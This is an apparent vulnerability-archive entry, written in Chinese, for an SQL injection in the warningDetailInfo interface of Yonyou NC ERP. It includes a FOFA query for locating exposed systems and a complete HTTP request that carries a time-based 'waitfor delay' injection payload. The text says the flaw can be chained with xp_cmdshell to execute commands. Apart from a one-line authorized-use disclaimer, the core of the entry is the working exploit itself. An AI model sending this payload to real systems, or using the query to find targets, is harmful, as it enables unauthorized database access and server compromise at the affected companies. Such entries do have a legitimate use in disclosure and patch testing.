---
title: 用友NC-warningDetailInfo接口存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2024-12-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8583.html
biupoc_url: https://poc.biu.life/ti/BNYajMj3iGSlXRB1imGuv90sIXq6pPlxVS47oxheoFpd6unsoposDCdHLRoRnLGRaLuXn8qrzmJVFDe7N5kyMsDS5DwEIvm8GB8aeo7DZ0U
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-warningDetailInfo%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2772494.html
- https://www.ddpoc.com/DVB-2024-8583.html
- https://github.com/zan8in/wy876-POC
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-warningDetailInfo%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 用友NC-warningDetailInfo接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BNYajMj3iGSlXRB1imGuv90sIXq6pPlxVS47oxheoFpd6unsoposDCdHLRoRnLGRaLuXn8qrzmJVFDe7N5kyMsDS5DwEIvm8GB8aeo7DZ0U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2024-12-13
- **PoC 状态**：Public

## 描述

用友NC是用友网络科技股份有限公司研发的一款大型erp企业管理系统与电子商务平台,专为大中型企业提供企业管理解决方案。它集成了财务、供应链、生产、销售、采购、人力资源等多方面的功能，帮助企业实现数字化管理，提升运营效率。用友NC-warningDetailInfo接口存在SQL注入漏洞,攻击者可以利用该漏洞获取数据库敏感信息。

## PoC

```http
## 用友NC-warningDetailInfo接口存在SQL注入漏洞



用友NC /ebvp/[infopub](https://cn-sec.com/archives/tag/infopub)/warningDetailInfo接口存在SQL注入漏洞，攻击者通过利用SQL注入漏洞配合数据库xp_cmdshell可以执行任意命令，从而控制服务器。经过分析与研判，该漏洞利用难度低，建议尽快修复。



影响范围：NC63、NC633、NC65



## fofa



```

app="用友-UFIDA-NC"

```



## poc



```

GET /ebvp/infopub/warningDetailInfo?pageId=login&pkMessage=1'waitfor+delay+'0:0:5'-- HTTP/1.1

Host: your-ip

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36

Content-Type: application/x-www-form-urlencoded

Accept-Encoding: gzip, deflate

Accept: */*

Connection: keep-alive

```



![用友NC warningDetailInfo接口存在SQL注入漏洞](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202405251322607.png)
```

独立文件：[`pocs/2024/2024_用友nc-warningdetailinfo接口存在sql注入漏洞.http`](../../pocs/2024/2024_用友nc-warningdetailinfo接口存在sql注入漏洞.http)


## 参考链接

- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-warningDetailInfo%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2772494.html
- https://www.ddpoc.com/DVB-2024-8583.html
- https://github.com/zan8in/wy876-POC
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-warningDetailInfo%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
